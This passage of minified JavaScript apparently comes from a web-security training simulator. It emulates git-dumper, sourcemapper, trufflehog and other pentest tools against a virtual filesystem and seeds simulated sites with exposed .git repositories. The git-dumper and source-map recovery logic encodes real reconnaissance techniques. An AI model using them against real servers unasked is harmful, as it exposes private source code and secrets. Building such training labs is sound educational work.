+0000",ce.author.t*1e3)}),E=ce.msg??"";for(let I of So(E,i))_(I,v("",1),"git");for(let[I,b]of c){if(Q.get(I)?.id===b.id||!C(I))continue;let $,w;try{$=Y.blob(b.id),w=Q.get(I)?Y.blob(Q.get(I).id):""}catch{continue}if(!(!cr($)||$.includes("\0")))for(let A of pr(Qn(w),Qn($),{ctx:0})){let j=A.L.filter(D=>D[0]==="+").map(D=>D[1]).join("");if(j){S.chunks++,S.bytes+=j.length;for(let D of So(Nt(j),i))_(D,v(I,A.b+Nt(j).slice(0,D.at).split(`
`).length),"git")}}}}}return m("info-0","finished scanning",{chunks:S.chunks,bytes:S.bytes,verified_secrets:0,unverified_secrets:S.n,scan_duration:`${Math.max(1,Math.round(e.sh.now()-p))}ms`,trufflehog_version:"3.90.5"}),e.sh.note("trufflehog",Z.join()),n.fail&&S.n&&!q?183:0}var Ka="applypatch-msg commit-msg post-commit post-receive post-update pre-applypatch pre-commit pre-push pre-rebase pre-receive prepare-commit-msg update".split(" "),Za=["main","master","staging","production","development"],Ti=e=>{let t=/^(\w+) \d+\0/.exec(e);if(!t)return null;let s=e.slice(t[0].length);if(t[1]==="commit")return[...s.split(`

`)[0].matchAll(/^(?:tree|parent) ([0-9a-f]{40})$/gm)].map(o=>o[1]);if(t[1]==="tag")return[...s.matchAll(/^object ([0-9a-f]{40})$/gm)].map(o=>o[1]).slice(0,1);if(t[1]!=="tree")return[];let n=[];for(let o=0;o<s.length;){let u=s.indexOf("\0",o);if(u<0)break;s.slice(o,s.indexOf(" ",o))!=="160000"&&n.push([...s.slice(u+1,u+21)].map(h=>h.charCodeAt(0).toString(16).padStart(2,"0")).join("")),o=u+21}return n};async function Ai(e){let t="usage: git-dumper [options] URL DIR",{o:s,rest:n}=lt(e.args,{"h|help":"bool",proxy:"str","X|method":"str","any-status":"bool","client-cert-p12":"str","client-cert-p12-password":"str","j|jobs":"int","r|retry":"int","t|timeout":"float",budget:"int","u|user-agent":"str","H|header":"many","b|branch":"many"},{on:(H,F)=>new ye(`${t}
git-dumper: error: ${H==="value"?`argument ${F}: expected one argument`:`unrecognized arguments: ${F}`}`,2)});if(s.help)return e.out(`${t}

Dump a git repository from a website.

positional arguments:
  URL                   url
  DIR                   output directory

options:
  -h, --help            show this help message and exit
  --proxy PROXY         use the specified proxy
  -X, --method METHOD   HTTP method to use for all requests (e.g. GET, POST)
  --any-status          accept any HTTP status code as long as the body is
                        non-empty and not HTML
  -j, --jobs JOBS       number of simultaneous requests
  -r, --retry RETRY     number of request attempts before giving up
  -t, --timeout TIMEOUT
                        maximum time in seconds before giving up
  --budget BUDGET       maximum number of requests before stopping (default 10000)
  -u, --user-agent USER_AGENT
                        user-agent to use for requests
  -H, --header HEADER   additional http headers, e.g \`NAME=VALUE\`
  -b, --branch BRANCHES
                        additional branch names to check for
`),0;let o=["URL","DIR"].slice(n.length);if(o.length)throw new ye(`${t}
git-dumper: error: the following arguments are required: ${o.join(", ")}`,2);if(n.length>2)throw new ye(`${t}
git-dumper: error: unrecognized arguments: ${n.slice(2).join(" ")}`,2);if(s["client-cert-p12"])throw new ye("git-dumper: error: --client-cert-p12 is not simulated here",2);let u=[];for(let H of s.header??[]){let F=H.indexOf("=");if(F<0)throw new ye(`${t}
git-dumper: error: invalid http header, please use \`NAME=VALUE\` format`,2);u.push([H.slice(0,F).trim(),H.slice(F+1).trim()])}let i=n[0].replace(/\/+$/,"");/^https?:\/\//.test(i)||(i="http://"+i),i.endsWith("HEAD")&&(i=i.slice(0,-4).replace(/\/+$/,"")),i.endsWith(".git")&&(i=i.slice(0,-4).replace(/\/+$/,""));let h=e.abs(n[1]),q=e.vfs.tryGet(h);if(q&&q.t!=="d")return e.err(`error: '${n[1]}' is not a directory
`),1;q?.c.size&&e.out(`Warning: Destination '${n[1]}' is not empty
`),q||e.vfs.mkdir(h,e.who,{parents:!0});let p=new Ye(e,{via:"git-dumper",ua:s["user-agent"]??"Mozilla/5.0 (Windows NT 10.0; rv:128.0) Gecko/20100101 Firefox/128.0",proxy:s.proxy,insecure:!0,timeout:s.timeout??3,threads:s.jobs??10,extra:u}),S=s.method??"GET",m=s["any-status"],P=H=>!m&&H.status!==200?`responded with status code ${H.status}`:H.body.length?/text\/html/i.test(H.headers.get("content-type")??"")?"responded with HTML":null:"responded with a zero-length body",O=new Set,y=s.budget||1e4,C=0,N=async H=>{if(O.has(H)||y<=0)return null;O.add(H),y--;let F=`${h}/${H}`;if(e.vfs.tryGet(F)?.t==="f")return e.out(`[-] Already downloaded ${i}/${H}
`),{body:e.vfs.tryGet(F).data,file:!0};let V=await p.send({url:`${i}/${H}`,method:S});return V.ok?(e.out(`[-] Fetching ${i}/${H} [${V.status}]
`),V):(e.err(`Task ${H} raised exception:
${V.error.text}
`),null)},Z=(H,F)=>{let V=F.file?null:P(F);if(V)return e.err(`[-] ${i}/${H} ${V}
`),!1;if(F.file)return!0;F.keep();let ne=`${h}/${H}`;e.vfs.mkdir(ne.slice(0,ne.lastIndexOf("/")),e.who,{parents:!0});let J=/[\x80-\xff\0]/.test(F.body);return e.vfs.write(ne,F.body,e.who,{bin:J}),C++,!0},_=await p.send({url:`${i}/.git/HEAD`,method:S});if(!_.ok)return e.out(`[-] Testing ${i}/.git/HEAD 
error: Unable to connect to ${i}. Error: ${_.error.text}
`),1;e.out(`[-] Testing ${i}/.git/HEAD [${_.status}]
`);let x=P(_);if(x)return e.err(`[-] ${i}/.git/HEAD ${x}
`),1;if(!/^(ref:.*|[0-9a-f]{40}$)/.test(_.text.trim()))return e.err(`error: ${i}/.git/HEAD is not a git HEAD file
`),1;let U=await p.send({url:`${i}/.git/`,method:S});e.out(`[-] Testing ${i}/.git/ [${U.status}]
`);let X=H=>[...new Set([...H.matchAll(/<a\s[^>]*href=["']?([^"'\s>]+)/gi)].map(F=>{try{return decodeURIComponent(F[1])}catch{return F[1]}}).filter(F=>!/^([/?#]|\.\.?(\/|$)|\w+:)/.test(F)&&!F.includes("..")))],Y=()=>{let H=h+"/.git",F=[],V=e.vfs.tryGet(H+"/config");V&&(e.vfs.write(H+"/config.disabled",V.data,e.who),e.vfs.remove(H+"/config",e.who),F.push(".git/config")),F.length&&e.out(`[-] Disabled ${F.length} attacker-controlled file(s), renamed to *.disabled: ${F.join(", ")}
`),y<=0&&e.err(`Warning: the request budget is used up, the result may be incomplete
`),e.out(`[-] Running git checkout .
`);for(let Q of["objects","refs"])e.vfs.exists(`${H}/${Q}`)||e.vfs.mkdir(`${H}/${Q}`,e.who,{parents:!0});let ne=new bs({vfs:e.vfs,who:e.who,now:()=>e.sh.now(),gd:H,wt:h,home:e.who.home}),J=0,ce=0;try{for(let[Q,c]of ne.index().E){if(/(^|\/)(\.\.|\.git)(\/|$)/.test(Q)){ce++;continue}try{if(!ne.has(c.id)){ce++;continue}hr(ne,Q,c),J++}catch{ce++}}}catch{}return e.sh.note("git-dumper",J),{n:J,bad:ce}};try{if(U.ok&&U.status===200&&/text\/html/i.test(U.headers.get("content-type")??"")&&X(U.text).includes("HEAD")){e.out(`[-] Fetching .git recursively
`);let E=[".git/",".gitignore"];for(;E.length;){let I=E.shift();if(I.endsWith("/")){if(O.has(I))continue;O.add(I);let b=await p.send({url:`${i}/${I}`,method:S});if(!b.ok)continue;if(e.out(`[-] Fetching ${i}/${I} [${b.status}]
`),b.status===200)for(let $ of X(b.text))E.push(I+$)}else{let b=await N(I);b&&Z(I,b)}}return Y(),0}e.out(`[-] Fetching common files
`);for(let E of[".gitignore",".git/COMMIT_EDITMSG",".git/description",...Ka.map(I=>`.git/hooks/${I}.sample`),".git/index",".git/info/exclude",".git/objects/info/packs"]){let I=await N(E);I&&Z(E,I)}e.out(`[-] Finding refs/
`);let H=[...Za];for(let E of s.branch??[])/^[A-Za-z0-9._-]+$/.test(E)?H.push(E):e.out(`Warning: ignoring invalid branch name '${E}'
`);let F=[".git/FETCH_HEAD",".git/HEAD",".git/ORIG_HEAD",".git/config",".git/info/refs",".git/logs/HEAD",...H.map(E=>`.git/logs/refs/heads/${E}`),".git/logs/refs/remotes/origin/HEAD",...H.map(E=>`.git/logs/refs/remotes/origin/${E}`),".git/logs/refs/stash",".git/packed-refs",...H.map(E=>`.git/refs/heads/${E}`),".git/refs/remotes/origin/HEAD",...H.map(E=>`.git/refs/remotes/origin/${E}`),".git/refs/stash",...H.map(E=>`.git/refs/wip/wtree/refs/heads/${E}`),...H.map(E=>`.git/refs/wip/index/refs/heads/${E}`)],V=new Set,ne=E=>{for(let I of E.matchAll(new RegExp("(?<![0-9a-f])[0-9a-f]{40}(?![0-9a-f])","g")))/^0+$/.test(I[0])||V.add(I[0])};for(;F.length;){let E=F.shift(),I=await N(E);if(!I||!Z(E,I))continue;let b=I.body;ne(b);for(let $ of b.matchAll(/(refs(?:\/[a-zA-Z0-9\-._*]+)+)/g)){let w=$[1];w.endsWith("*")||F.push(`.git/${w}`,`.git/logs/${w}`)}}e.out(`[-] Finding packs
`);let J=e.vfs.tryGet(h+"/.git/objects/info/packs");for(let E of(J?.data??"").matchAll(/pack-([a-f0-9]{40})\.pack/g))for(let I of["idx","pack"]){let b=`.git/objects/pack/pack-${E[1]}.${I}`,$=await N(b);$&&Z(b,$)}e.out(`[-] Finding objects
`);let ce=e.vfs.tryGet(h+"/.git/index");if(ce)try{for(let E of dr.parse(ce.data).all())V.add(E.id)}catch(E){e.err(`[-] Skipping unparseable .git/index: ${E.message}
`)}let Q=new Set;try{let E=new bs({vfs:e.vfs,who:e.who,gd:h+"/.git"});for(let I of E.packs())for(let[b,$]of I.map){Q.add(b);for(let w of Ti(`${$.type} 0\0${$.data}`)??[])V.add(w)}}catch(E){e.err(`[-] Skipping unparseable pack: ${E.message}
`)}e.out(`[-] Fetching objects
`);let c=[...V],v=new Set(c);for(;c.length;){let E=c.shift();if(Q.has(E))continue;let I=`.git/objects/${E.slice(0,2)}/${E.slice(2)}`,b=await N(I);if(!b||!Z(I,b))continue;let $;try{$=Ti(ur(b.body).data)}catch{$=null}if(!$){e.err(`[-] ${i}/${I} is not a git object
`),e.vfs.remove(`${h}/${I}`,e.who);continue}for(let w of $)v.has(w)||(v.add(w),c.push(w))}return Y(),0}catch(H){throw H instanceof ht&&e.err(`
Interrupted
`),H}}var Ri=`Usage of sourcemapper:
  -dir string
    	Directory of .map files to process recursively
  -header value
    	A header to send with the request, similar to curl's -H. Can be set multiple times
  -help
    	Show help
  -insecure
    	Ignore invalid TLS certificates
  -jsurl string
    	URL to JavaScript file
  -output string
    	Source file output directory - REQUIRED
  -proxy string
    	Proxy URL
  -url string
    	URL or path to the Sourcemap file
`;async function Li(e){let{o:t}=Ct(e.args,{dir:"str",header:"many",help:"bool",h:"bool",insecure:"bool",jsurl:"str",output:"str",proxy:"str",url:"str"},{code:2,usage:Ri});if(t.help||t.h||!t.output||!(t.url||t.jsurl||t.dir))return e.err(Ri),0;let s=m=>e.err(yn(e,m)),n=(t.header??[]).map(m=>[m.slice(0,m.indexOf(":")).trim(),m.slice(m.indexOf(":")+1).trim()]).filter(m=>m[0]),o=t.dir?null:new Ye(e,{via:"sourcemapper",ua:"Go-http-client/1.1",proxy:t.proxy,insecure:!!t.insecure,timeout:30,extra:n}),u=e.abs(t.output),i=m=>(s(m),1),h=0,q=m=>!Array.isArray(m.sources)||!m.sources.length?i("[!] No sources found."):!Array.isArray(m.sourcesContent)||!m.sourcesContent.length?i("[!] No source content found."):(m.sources.forEach((P,O)=>{let y=[],C=String((m.sourceRoot&&!/^\w+:|^\//.test(P)?m.sourceRoot.replace(/\/?$/,"/"):"")+P).replace(/[<>|"\0]/g,"");for(let x of C.split("/"))!x||x==="."||(x===".."?y.pop():y.push(x));if(!y.length)return;let N=m.sourcesContent[O]??"",Z=`${u}/${y.join("/")}`;s(`[+] Writing ${new TextEncoder().encode(N).length} bytes to ${t.output.replace(/\/$/,"")}/${y.join("/")}.`);let _=Z.slice(0,Z.lastIndexOf("/"));e.vfs.exists(_)||e.vfs.mkdir(_,e.who,{parents:!0}),e.vfs.write(Z,N,e.who),h++}),0),p=async m=>{let P;if(s(`[+] Retrieving Sourcemap from ${m.length>1e3?m.slice(0,1e3):m}...`),/^data:/.test(m)){let y=/^data:[^,]*,(.*)$/s.exec(m);try{P=/;base64/.test(m)?new TextDecoder().decode(Uint8Array.from(atob(y[1]),C=>C.charCodeAt(0))):decodeURIComponent(y[1])}catch{return i("[!] Could not decode the data URI")}}else if(/^https?:\/\//.test(m)){let y=await o.send({url:m});if(!y.ok)return i(`Get "${m}": ${y.error.text}`);y.status!==200&&(s(`[!] WARNING - non-200 status code: ${y.status} - Confirm this URL contains valid source map manually!`),s("[!] WARNING - sourceMap URL request return != 200 - however, body length > 0 so continuing... ")),P=y.text}else if(P=xe(e,m),P===null)return i(`open ${m}: no such file or directory`);s(`[+] Read ${new TextEncoder().encode(P).length} bytes, parsing JSON.`);let O;try{O=JSON.parse(P.replace(/^\)\]\}'[^\n]*\n/,""))}catch{return s(`[!] Error parsing JSON - confirm ${m} is a valid JS sourcemap`),i(P.trim()?`invalid character '${P.trim()[0]}' looking for beginning of value`:"unexpected end of JSON input")}return s(`[+] Retrieved Sourcemap with version ${O?.version??0}, containing ${O?.sources?.length??0} entries.`),q(O??{})},S=0;if(t.dir){let m=[],P=O=>{let y=e.vfs.tryGet(O,{who:e.who});if(y?.t==="d")for(let C of[...y.c.keys()].sort())P(`${O}/${C}`);else y&&/\.map$/.test(O)&&m.push(O)};if(P(e.abs(t.dir)),!m.length)return i("[!] No .map files found");for(let O of m)S=await p(O)||S}else if(t.jsurl){if(s(`[+] Retrieving JavaScript from URL: ${t.jsurl}.`),!Oe(t.jsurl))return i(`parse "${t.jsurl}": invalid URI for request`);let m=await o.send({url:t.jsurl});if(!m.ok)return i(`Get "${t.jsurl}": ${m.error.text}`);m.status!==200&&s(`[!] WARNING - non-200 status code: ${m.status} - Confirm this URL contains valid source map manually!`);let P=m.headers.get("sourcemap")??m.headers.get("x-sourcemap");if(P?s(`[.] Found SourceMap URI in response headers: ${P.slice(0,40)}...`):(P=[...m.text.matchAll(/\/\/[@#] sourceMappingURL=(\S+)/g)].at(-1)?.[1],P&&s(`[.] Found SourceMap in JavaScript body: ${P.slice(0,40)}...`)),!P)return i("[!] No sourcemap URL found");S=await p(/^data:/.test(P)?P:Ve(t.jsurl,P))}else S=await p(t.url);return S||s("[+] Done"),e.sh.note("sourcemapper",h),S}function Ni(e){for(let t of e.arsenal?.leak??[]){let s=e.web?.site(t.host);if(!s)throw new Error(`arsenal: leak: there is no site ${t.host}`);let n=e.vfs,o=t.path;t.repo&&(n=new jo,n.quiet=!0,o="/r",gr({...e,vfs:n,now:e.now,users:e.users,user:e.user??"learner",desk:null,note(){}},{...t.repo,path:o},null));let u=n.tryGet(o+"/.git");if(!u)throw new Error(`arsenal: leak: no repository in ${o}`);let i=(t.at??"/").replace(/\/?$/,"/")+".git",h=(S,m)=>`<html>
<head><title>Index of ${S}/</title></head>
<body>
<h1>Index of ${S}/</h1><hr><pre><a href="../">../</a>
${[...m.c].sort((P,O)=>(O[1].t==="d")-(P[1].t==="d")||(P[0]<O[0]?-1:1)).map(([P,O])=>{let y=P+(O.t==="d"?"/":"");return`<a href="${y}">${y}</a>`}).join(`
`)}
</pre><hr></body>
</html>
`,q=(S,m)=>{if(S.t==="d"){t.listing&&s.put(m+"/",{body:h(m,S),type:"text/html"});for(let[P,O]of S.c)q(O,`${m}/${P}`)}else if(S.t==="f"){let P=S.dyn?S.dyn():S.data;s.put(m,{...S.bin?{bytes:P}:{body:P},type:/\/(objects|index$)/.test(m)?"application/octet-stream":"text/plain"})}};q(u,i);let p=s.def.before;s.def.before=async(S,m)=>{let P=S.path?.startsWith(i+"/")&&(S.method==="GET"||S.method==="HEAD")?s.files[S.path]:null;return P?m.file(P):p?.(S,m)}}}var Kc={ffuf:yr,gobuster:vr,feroxbuster:kr,whatweb:Lr,wafw00f:Nr,nikto:Or,httpx:jr,subfinder:Cr,hydra:Ir,hashcat:Vr,john:Qr,jwt_tool:io,"jwt_tool.py":io,sqlmap:ti,http:ho("http"),https:ho("https"),wfuzz:ri,nuclei:ai,arjun:ui,gf:pi,waybackurls:hi,gau:mi,testssl:$o,"testssl.sh":$o,qpscan:gi,semgrep:bi,trufflehog:ki,"git-dumper":Ai,sourcemapper:Li};function Zc(e,t){if(e.arsenal=t?.arsenal??{},e.vfs){Wo(e.vfs,e.now()-40*864e5,{...Wr,...Object.fromEntries(Object.entries(vi).map(([o,u])=>[`/usr/share/semgrep-rules/${o}`,u]))});let s=e.user??"learner",n=e.home??`/home/${s}`;if(e.vfs.tryGet(n)?.t==="d"){let o=(u,i)=>{e.vfs.tryGet(`${n}/${u}`)||e.vfs.put(`${n}/${u}`,{data:i,owner:s,mtime:e.now()-2592e6})};for(let[u,i]of Object.entries(li))o(`nuclei-templates/${u}`,i);for(let[u,i]of Object.entries(di()))o(`.gf/${u}`,i)}}if(Ni(e),(t?.kits??[]).includes("python")){let s=import("/tracks/web/assets/pyweb.2QHLOAZP.8388f4.js").then(n=>n.install());for(let n of["python3","python3.12"]){let o=fn[n];o&&!o.arsenal&&(fn[n]=async u=>(await s,o(u)),fn[n].arsenal=!0)}}}export{Kc as commands,_i as man,Zc as setup};
